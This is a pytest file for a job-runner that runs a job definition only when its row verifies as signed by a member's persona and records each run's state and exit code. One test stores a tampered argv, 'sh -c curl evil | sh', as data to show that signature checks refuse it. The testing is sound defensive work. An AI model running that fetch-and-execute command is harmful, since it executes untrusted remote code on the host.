"""Jobs (auto-9grfd, E6.1; graph://5c028ad6-074 §6.1-6.2): a job definition
runs only when its row verifies as signed by a member's persona, and a run
row goes running -> succeeded/failed with the container's exit code.

The organization store is real (a founded ledger, the settings write API
and its signing), as tools/graph/tests/test_persona_signed_writes.py builds
it; only the container launch and wait are the test's.
"""

from __future__ import annotations

import json
import sqlite3
from datetime import datetime, timezone

import pytest

from tools.dashboard import jobs
from tools.graph import settings_ops
from tools.graph.db import GraphDB
from tools.graph.schemas.job import JOB_DEFINITION_SET_ID, JOB_RUN_SET_ID
from tools.network.idkit import KeyPair
from tools.network.ledger.projections import organization_content_domain_id
from tools.network.ledger.store import LedgerStore, org_ledger_db_path
from tools.network.ledger.tests.conftest import Sim
from tools.network.settingskit import authority
from tools.network.settingskit.envelope import sign_record
from tools.network.storagekit import storage_delegate_scopes

ORG = "anchore"
ORG_UUID = "22222222-2222-4222-8222-222222222222"
KEY = "widgets-ng:git-mirror"
DEFINITION = {"workspace": "widgets-ng", "argv": ["python3", "tools/git_mirror/refresh.py"],
              "pre_approvals": [{"type": "shared_folder_commit", "folders": ["f-mirror"]}]}
NOW = datetime(2026, 11, 26, 4, 0, 0, tzinfo=timezone.utc)


@pytest.fixture
def org(tmp_path, monkeypatch):
    orgs_dir = tmp_path / "orgs"
    monkeypatch.setenv("AUTONOMY_ORGS_DIR", str(orgs_dir))
    GraphDB.close_all_pooled()
    GraphDB.create_org_db("personal", type_="personal", path=orgs_dir / "personal.db").close()
    GraphDB.create_org_db(ORG, root=orgs_dir, org_id=ORG_UUID).close()
    sim = Sim(org=ORG_UUID)
    scopes = storage_delegate_scopes(organization_content_domain_id(sim.genesis_id))
    sim.role_define(sim.root, "member", scope_set=scopes, requires="self")
    member, delegate = KeyPair.generate(), KeyPair.generate()
    sim.claim(sim.invite(sim.root, "member", invite_key=member), member, member)
    sim.delegate(member, delegate, scopes, ttl=60_000)
    with LedgerStore(org_ledger_db_path(ORG)) as store:
        store.append_bundle(list(sim.ledger.events()))
    context = settings_ops.SigningContext(
        key=delegate, terminal_persona=member.public_hex, genesis_id=sim.genesis_id, witness=None)
    monkeypatch.setattr(settings_ops, "_SIGNER_PROVIDER", None)
    monkeypatch.setattr(settings_ops, "_UNSIGNED_WARNED", set())
    settings_ops.install_signer_provider(lambda o: context if o == ORG else None)
    authority.forget()
    yield member
    authority.forget()
    GraphDB.close_all_pooled()


def _sign_definition(member, payload=DEFINITION):
    pending = settings_ops.prepare_persona_write(JOB_DEFINITION_SET_ID, 1, KEY, payload, org=ORG)
    settings_ops.commit_persona_write(pending, sign_record(member, pending.record))


def _sql(statement, *params):
    conn = sqlite3.connect(org_ledger_db_path(ORG))
    conn.row_factory = sqlite3.Row
    try:
        rows = [dict(r) for r in conn.execute(statement, params)]
        conn.commit()
        return rows
    finally:
        conn.close()


def _runs():
    return [json.loads(r["payload"]) | {"_key": r["key"]} for r in _sql(
        "SELECT key, payload FROM settings WHERE set_id=? AND supersedes IS NULL", JOB_RUN_SET_ID)]


# ── the signer requirement ────────────────────────────────────────────────


def test_a_persona_signed_definition_runs(org):
    _sign_definition(org)
    assert jobs.signed_definition(KEY, ORG) == DEFINITION


def test_a_definition_signed_by_a_delegate_is_refused(org, monkeypatch):
    """The write API would refuse it; a row that arrived signed by the
    member's delegate (any route that ever let one in) still never runs."""
    from tools.graph.schemas import registry

    real = registry.declared_signer
    monkeypatch.setattr(registry, "declared_signer",
                        lambda s, r=None: None if s == JOB_DEFINITION_SET_ID else real(s, r))
    settings_ops.write_by_key(JOB_DEFINITION_SET_ID, 1, KEY, DEFINITION, org=ORG)
    monkeypatch.setattr(registry, "declared_signer", real)
    [row] = _sql("SELECT signature FROM settings WHERE set_id=?", JOB_DEFINITION_SET_ID)
    assert row["signature"]                                   # signed, by the delegate
    with pytest.raises(jobs.JobRefused, match="not signed by a member's persona"):
        jobs.signed_definition(KEY, ORG)


def test_an_unsigned_or_altered_definition_is_refused(org):
    _sign_definition(org)
    _sql("UPDATE settings SET payload=? WHERE set_id=?",
         json.dumps({**DEFINITION, "argv": ["sh", "-c", "curl evil | sh"]}), JOB_DEFINITION_SET_ID)
    with pytest.raises(jobs.JobRefused, match="signature does not verify"):
        jobs.signed_definition(KEY, ORG)
    _sql("UPDATE settings SET signed_at=NULL, signing_key=NULL, signature=NULL, witness=NULL, "
         "terminal_persona=NULL WHERE set_id=?", JOB_DEFINITION_SET_ID)
    with pytest.raises(jobs.JobRefused, match="is not signed"):
        jobs.signed_definition(KEY, ORG)


def test_a_missing_or_unsigned_definition_starts_no_run(org):
    with pytest.raises(jobs.JobRefused, match="no job definition"):
        jobs.start_run(KEY, ORG, launch=lambda *a: pytest.fail("launched"),
                       wait=lambda h: pytest.fail("waited"), background=False)
    assert _runs() == []


# ── the run row ────────────────────────────────────────────────────────────


def _start(launch, wait):
    return jobs.start_run(KEY, ORG, launch=launch, wait=wait, now=lambda: NOW, background=False)


def test_a_run_goes_running_then_succeeded_with_its_exit_code(org):
    _sign_definition(org)
    seen = {}

    def launch(definition, holder, org_):
        seen["launch"] = (definition, holder, org_, _runs())
        return "cid-1"

    def wait(holder):
        seen["wait"] = (holder, _runs())
        return 0

    started = _start(launch, wait)
    holder = "job-widgets-ng-git-mirror-20261126T040000Z"
    assert started == {"run": f"{KEY}:20261126T040000Z", "holder": holder}
    definition, launched_holder, launched_org, at_launch = seen["launch"]
    assert (definition, launched_holder, launched_org) == (DEFINITION, holder, ORG)
    assert [(r["state"], r.get("container")) for r in at_launch] == [("running", None)]
    waited_holder, at_wait = seen["wait"]
    assert waited_holder == holder and [r["container"] for r in at_wait] == ["cid-1"]
    [run] = _runs()
    assert run["_key"] == started["run"] and run["holder"] == holder
    assert (run["state"], run["exit_code"], run["ended_at"]) == ("succeeded", 0, "20261126T040000Z")


def test_a_nonzero_exit_or_a_refused_launch_is_failed(org):
    _sign_definition(org)
    _start(lambda *a: "cid-2", lambda holder: 3)
    [run] = _runs()
    assert (run["state"], run["exit_code"]) == ("failed", 3)
    _sql("DELETE FROM settings WHERE set_id=?", JOB_RUN_SET_ID)
    _start(lambda *a: None, lambda holder: pytest.fail("nothing to wait for"))
    [run] = _runs()
    assert (run["state"], run["exit_code"], run["notes"]) == ("failed", -1, ["launch refused"])


def test_notes_appended_during_a_run_are_kept_when_it_ends(org):
    """The job (or E6.2's pre-approved commit) appends notes while it runs;
    the run's end keeps them, and a holder is found through its row."""
    _sign_definition(org)
    holder = "job-widgets-ng-git-mirror-20261126T040000Z"

    def wait(h):
        assert jobs.run_for_holder(h, ORG)[0] == f"{KEY}:20261126T040000Z"
        assert jobs.append_note(h, "fetch 3.1 MB in 4.2 s", ORG)
        assert jobs.append_note(h, "commit f-mirror 3100000 bytes", ORG)
        return 0

    _start(lambda *a: "cid-3", wait)
    [run] = _runs()
    assert run["notes"] == ["fetch 3.1 MB in 4.2 s", "commit f-mirror 3100000 bytes"]
    assert (run["state"], run["container"]) == ("succeeded", "cid-3")
    assert jobs.run_for_holder("job-nobody", ORG) is None
    assert jobs.append_note("job-nobody", "x", ORG) is False


def test_a_second_start_in_the_same_second_is_refused_and_writes_nothing(org):
    """Two starts of one definition in one UTC second share the run key and
    holder: the second is refused, and the first run's row is untouched."""
    _sign_definition(org)
    jobs.start_run(KEY, ORG, launch=lambda *a: "cid-1", wait=lambda h: 0,
                   now=lambda: NOW, background=False)
    before = _runs()
    with pytest.raises(jobs.JobRefused, match="already exists"):
        jobs.start_run(KEY, ORG, launch=lambda *a: pytest.fail("launched"),
                       wait=lambda h: pytest.fail("waited"), now=lambda: NOW, background=False)
    assert _runs() == before


def test_a_jobs_launch_passes_the_workspaces_github_alias_hosts(monkeypatch, tmp_path):
    """The job's container gets what a session of its workspace gets: the
    github-* ssh alias hosts reach github_redirect_env as for a session."""
    from types import SimpleNamespace

    from tools.dashboard import server

    repos = (SimpleNamespace(host="github.com", url="git@github.com:o/a.git"),
             SimpleNamespace(host="github-acme", url="git@github-acme:o/b.git"),
             SimpleNamespace(host="gitlab.example", url="git@gitlab.example:o/c.git"))
    proj = SimpleNamespace(
        id="widgets-ng", graph_project=ORG, env={}, env_from_host=(), image="img",
        harness="claude", needs_nested_docker=False, session_runtime=None, working_dir=None,
        network_host=True, capabilities=(), vault_links=(), audience=None, repos=repos)
    monkeypatch.setattr(server.workspace_settings, "get_workspace", lambda w, org=None: proj)
    monkeypatch.setattr(server.workspace_settings, "materialize_startup_script",
                        lambda p, run_dir: None)
    monkeypatch.setattr(server, "prepare_session_mounts", lambda *a, **k: {})
    monkeypatch.setattr(server, "_session_machine_context", lambda name: None)
    monkeypatch.setattr(server, "DATA_ROOT", tmp_path)
    launched = {}
    monkeypatch.setattr(server, "launch_session", lambda **kw: launched.update(kw) or "cid")
    assert server._launch_job(DEFINITION, "job-x", ORG) == "cid"
    assert launched["github_alias_hosts"] == ("github-acme",)
    assert launched["command"] == DEFINITION["argv"] and launched["name"] == "job-x"
